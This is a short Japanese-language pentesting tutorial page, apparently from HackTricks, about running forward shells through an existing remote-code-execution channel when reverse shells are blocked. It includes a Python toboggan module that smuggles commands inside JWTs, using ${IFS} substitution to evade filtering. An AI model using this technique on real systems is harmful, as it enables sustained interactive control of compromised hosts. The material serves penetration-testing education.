# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>既存の RCE チャネルを介したフォワードシェル

{{#include ../banners/hacktricks-training.md}}


RCE は利用できるものの、ファイアウォール、NAT、または送信フィルタリングによってリバースシェルがブロックされる場合、RCE チャネルを介したフォワードシェルで半対話型のセッションを確立できます。<sup>[[1]](#references)</sup>

この用途に推奨されるツールは[toboggan](https://github.com/n3rada/toboggan.git)です。コマンド実行プリミティブを対話型セッションで利用できるようにします。<sup>[[1]](#references)</sup>

toboggan を使用するには、対象システムの RCE コンテキストに合わせた Python モジュールを作成します。モジュールのインターフェースでは、コマンドの出力を返す`execute(command, timeout)`関数が必要です。<sup>[[1]](#references)</sup>たとえば、`nix.py`という名前のモジュールは、次のように構成できます。

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

toboggan の現在のコマンドライン形式でモジュールを実行します。<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

これにより、対話型セッションが開始されます。組み込みの Burp Suite バックエンドを使用する場合は、`toboggan --request burp_request.xml`を指定します。コマンドラッパーのバックエンドを使用する場合は、`toboggan --exec-wrapper '<command_template>'`を指定します。<sup>[[1]](#references)</sup>

もう1つの選択肢は、`IppSec`のフォワードシェル実装[**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)です。<sup>[[2]](#references)</sup>

次の部分を変更する必要があります。<sup>[[2]](#references)</sup>

- 脆弱なホストのURL
- ペイロードのプレフィックスとサフィックス（あれば）
- ペイロードの送信方法（ヘッダー？データ？追加情報？）

次に、**コマンドを送信**するか、**完全な PTY を取得するために`upgrade`コマンド**を使用できます。この実装は約1.3秒間隔で出力をポーリングします。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [そり](https://github.com/n3rada/toboggan)
- [2] [フォワードシェル](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
